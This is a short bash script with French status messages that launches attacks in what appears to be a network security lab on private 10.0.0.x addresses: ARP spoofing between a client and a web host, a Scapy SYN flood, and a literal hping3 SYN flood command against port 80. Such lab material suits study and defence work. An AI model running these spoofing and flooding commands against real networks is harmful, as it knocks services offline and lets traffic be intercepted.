#!/usr/bin/env bash
set -e

ATTACK=${1:-help}
IFACE=${2:-atk-eth0}

case "$ATTACK" in
  arp)
    echo "[*] Lancement de l'attaque ARP Spoofing (c1 <-> web)..."
    python3 attacks/arp_spoof.py 10.0.0.1 10.0.0.2 "$IFACE"
    ;;
  dos-scapy)
    echo "[*] Lancement du SYN Flood Scapy vers web (10.0.0.2:80)..."
    python3 attacks/dos_flood.py 10.0.0.2 80 0
    ;;
  dos-hping)
    echo "[*] Lancement du SYN Flood hping3 vers web (10.0.0.2:80)..."
    hping3 -S -p 80 --flood 10.0.0.2
    ;;
  *)
    echo "Usage: $0 {arp|dos-scapy|dos-hping} [interface]"
    exit 1
    ;;
esac
